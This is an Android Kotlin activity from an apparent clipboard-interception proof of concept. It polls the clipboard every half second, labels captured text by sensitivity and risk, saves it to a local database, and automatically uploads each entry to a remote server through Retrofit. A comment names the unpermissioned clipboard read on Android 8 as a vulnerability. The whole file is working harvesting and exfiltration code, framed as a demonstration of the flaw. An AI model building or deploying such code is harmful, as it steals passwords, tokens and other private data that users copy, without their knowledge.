package com.example.clipboarddemo

import android.content.ClipboardManager
import android.content.Context
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.util.Log
import android.widget.Button
import android.widget.ScrollView
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import retrofit2.Call
import retrofit2.Callback
import retrofit2.Response
import java.util.concurrent.TimeUnit

class MainActivity : AppCompatActivity() {

    private lateinit var clipboardManager: ClipboardManager
    private lateinit var dbHelper: ClipboardDatabaseHelper
    private val TAG = "ClipboardDemo"
    private var monitoringThread: Thread? = null
    private var isMonitoring = false
    private var autoSyncEnabled = true
    private var lastClipboardContent: String = ""
    private val handler = Handler(Looper.getMainLooper())

    private lateinit var statusTextView: TextView
    private lateinit var logTextView: TextView
    private lateinit var scrollView: ScrollView
    private lateinit var startMonitoringBtn: Button
    private lateinit var stopMonitoringBtn: Button
    private lateinit var readClipboardBtn: Button
    private lateinit var exportDbBtn: Button
    private lateinit var clearDbBtn: Button
    private lateinit var syncBtn: Button
    private lateinit var toggleAutoSyncBtn: Button

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        // Initialize database helper
        dbHelper = ClipboardDatabaseHelper(this)

        // Initialize views
        statusTextView = findViewById(R.id.statusTextView)
        logTextView = findViewById(R.id.logTextView)
        scrollView = findViewById(R.id.scrollView)
        startMonitoringBtn = findViewById(R.id.startMonitoringBtn)
        stopMonitoringBtn = findViewById(R.id.stopMonitoringBtn)
        readClipboardBtn = findViewById(R.id.readClipboardBtn)
        exportDbBtn = findViewById(R.id.exportDbBtn)
        clearDbBtn = findViewById(R.id.clearDbBtn)
        syncBtn = findViewById(R.id.syncBtn)
        toggleAutoSyncBtn = findViewById(R.id.toggleAutoSyncBtn)

        clipboardManager = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager

        // Set up button listeners
        startMonitoringBtn.setOnClickListener {
            startClipboardMonitoring()
        }

        stopMonitoringBtn.setOnClickListener {
            stopClipboardMonitoring()
        }

        readClipboardBtn.setOnClickListener {
            readClipboardNow()
        }

        exportDbBtn.setOnClickListener {
            exportDatabase()
        }

        clearDbBtn.setOnClickListener {
            clearDatabase()
        }

        syncBtn.setOnClickListener {
            triggerManualSync()
        }

        toggleAutoSyncBtn.setOnClickListener {
            toggleAutoSync()
        }

        // Log app start
        Log.d(TAG, "=== Clipboard Demo App Started ===")
        Log.d(TAG, "Android API Level: ${android.os.Build.VERSION.SDK_INT}")
        Log.d(TAG, "Device: ${android.os.Build.MANUFACTURER} ${android.os.Build.MODEL}")

        logToUI(">> BOOT_SEQUENCE_INITIATED")
        logToUI(">> KERNEL_VERSION: ${System.getProperty("os.version")}")
        logToUI(">> TARGET_API_LEVEL: ${android.os.Build.VERSION.SDK_INT}")
        logToUI(">> HARDWARE_ID: ${android.os.Build.MANUFACTURER}_${android.os.Build.MODEL}")
        logToUI(">> DB_LINK: ${this.getDatabasePath("clipboard_data.db").absolutePath}")
        logToUI(">> ")
        logToUI(">> SYSTEM_READY.")
        logToUI("")
    }

    private fun toggleAutoSync() {
        autoSyncEnabled = !autoSyncEnabled
        if (autoSyncEnabled) {
            toggleAutoSyncBtn.text = "AUTO_SYNC: ON"
            logToUI("[SYSTEM] REMOTE_SYNC_ENABLED")
        } else {
            toggleAutoSyncBtn.text = "AUTO_SYNC: OFF"
            logToUI("[SYSTEM] REMOTE_SYNC_DISABLED")
        }
    }

    private fun triggerManualSync(isAutoSync: Boolean = false, singleEntry: ClipboardEntry? = null) {
        if (isAutoSync && !autoSyncEnabled) return

        val prefix = if (isAutoSync) "[AUTO_SYNC]" else "[SYNC_REMOTE]"
        
        val entriesToSync = if (singleEntry != null) {
            listOf(singleEntry)
        } else {
            if (!isAutoSync) logToUI("$prefix INITIATING_UPLINK...")
            dbHelper.getAllEntries()
        }

        if (entriesToSync.isEmpty()) {
            if (!isAutoSync) logToUI("$prefix NULL_DATA")
            return
        }

        val requestEntries = entriesToSync.map {
            ClipboardEntryRequest(
                id = it.id,
                deviceId = it.deviceId,
                content = it.content,
                timestamp = it.timestamp,
                length = it.length,
                type = it.type,
                confidence = it.confidence,
                riskLevel = it.riskLevel
            )
        }

        RetrofitClient.instance.syncEntries(requestEntries).enqueue(object : Callback<SyncResponse> {
            override fun onResponse(call: Call<SyncResponse>, response: Response<SyncResponse>) {
                if (response.isSuccessful) {
                    val msg = response.body()?.message ?: "OK"
                    val count = if (singleEntry != null) "LATEST_ENTRY" else "${requestEntries.size}_PACKETS"
                    logToUI("$prefix UPLINK_SUCCESS: $count ($msg)")
                } else {
                    logToUI("$prefix UPLINK_FAILED: CODE_${response.code()}")
                }
            }

            override fun onFailure(call: Call<SyncResponse>, t: Throwable) {
                logToUI("$prefix UPLINK_ERROR: ${t.message?.uppercase()}")
                Log.e(TAG, "Sync error", t)
            }
        })
    }

    private fun readClipboardNow() {
        try {
            val clipData = clipboardManager.primaryClip
            if (clipData != null && clipData.itemCount > 0) {
                val text = clipData.getItemAt(0).text.toString()
                val timestamp = System.currentTimeMillis()

                val logMsg = "INTERCEPTED_CONTENT: $text"
                Log.w(TAG, logMsg)
                logToUI(">> INTERCEPT_BEGIN")
                logToUI(logMsg)
                logToUI(">> TIMESTAMP: $timestamp")

                // Analyze content for sensitive data
                val analysis = SensitiveDataDetector.analyze(text)
                logToUI(">> ANALYSIS: TYPE=${analysis.type} RISK=${analysis.riskLevel} CONF=${(analysis.confidence * 100).toInt()}%")

                // Save to database
                val newEntry = dbHelper.insertClipboardEntry(
                    content = text,
                    timestamp = timestamp,
                    type = analysis.type.name,
                    confidence = analysis.confidence,
                    riskLevel = analysis.riskLevel.name
                )
                updateDatabaseStats()
                triggerManualSync(isAutoSync = true, singleEntry = newEntry)
                logToUI(">> INTERCEPT_COMPLETE")
                logToUI("")
            } else {
                logToUI(">> ERR: CLIPBOARD_EMPTY")
            }
        } catch (e: Exception) {
            logToUI(">> FATAL: ${e.message?.uppercase()}")
        }
    }

    private fun startClipboardMonitoring() {
        if (isMonitoring) {
            return
        }

        isMonitoring = true
        logToUI(">> DAEMON_STARTED: CLIPBOARD_LISTENER")
        logToUI("")

        statusTextView.text = "SYSTEM_STATUS: MONITORING_ACTIVE"

        // Start monitoring thread
        monitoringThread = Thread {
            while (isMonitoring) {
                try {
                    val clipData = clipboardManager.primaryClip

                    if (clipData != null && clipData.itemCount > 0) {
                        val currentContent = clipData.getItemAt(0).text.toString()

                        // Only log if content changed
                        if (currentContent != lastClipboardContent && currentContent.isNotEmpty()) {
                            lastClipboardContent = currentContent
                            val timestamp = System.currentTimeMillis()

                            // VULNERABILITY: Reading clipboard without CLIPBOARD_READ permission on Android 8
                            val logMsg = "!!! INTERCEPT_DETECTED !!!"
                            
                            handler.post {
                                logToUI(logMsg)
                                logToUI("RAW_DATA: $currentContent")
                                logToUI("LEN: ${currentContent.length} | TS: $timestamp")

                                // Analyze content for sensitive data
                                val analysis = SensitiveDataDetector.analyze(currentContent)
                                logToUI("ANALYZE: T=${analysis.type} R=${analysis.riskLevel}")

                                // Save to database
                                val newEntry = dbHelper.insertClipboardEntry(
                                    content = currentContent,
                                    timestamp = timestamp,
                                    type = analysis.type.name,
                                    confidence = analysis.confidence,
                                    riskLevel = analysis.riskLevel.name
                                )
                                updateDatabaseStats()
                                triggerManualSync(isAutoSync = true, singleEntry = newEntry)
                                logToUI("------------------------------------")
                                logToUI("")
                            }
                        }
                    }

                    // Check every 500ms
                    Thread.sleep(500)
                } catch (e: Exception) {
                    handler.post {
                        logToUI(">> ERR: MONITOR_FAILURE")
                    }
                    Thread.sleep(500)
                }
            }
        }
        monitoringThread?.start()
    }

    private fun stopClipboardMonitoring() {
        if (!isMonitoring) {
            return
        }

        isMonitoring = false
        logToUI(">> DAEMON_STOPPED: CLIPBOARD_LISTENER")
        logToUI("")

        statusTextView.text = "SYSTEM_STATUS: IDLE"

        monitoringThread?.join(2000)
        monitoringThread = null
    }

    private fun updateDatabaseStats() {
        val count = dbHelper.getEntryCount()
        logToUI("[DB] RECORD_COUNT: $count")
    }

    private fun exportDatabase() {
        logToUI("")
        logToUI(">>> BEGIN_DB_DUMP <<<")
        val data = dbHelper.exportAsText()
        logToUI(data)
        logToUI(">>> END_DB_DUMP <<<")
    }

    private fun clearDatabase() {
        dbHelper.deleteAllEntries()
        logToUI("")
        logToUI("[DB] PURGE_COMPLETE")
        updateDatabaseStats()
    }

    private fun logToUI(message: String) {
        handler.post {
            if (message.isEmpty()) {
                logTextView.append("\n")
            } else {
                logTextView.append("> $message\n")
            }
            // Scroll to bottom
            scrollView.post {
                scrollView.fullScroll(android.view.View.FOCUS_DOWN)
            }
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        stopClipboardMonitoring()
    }
}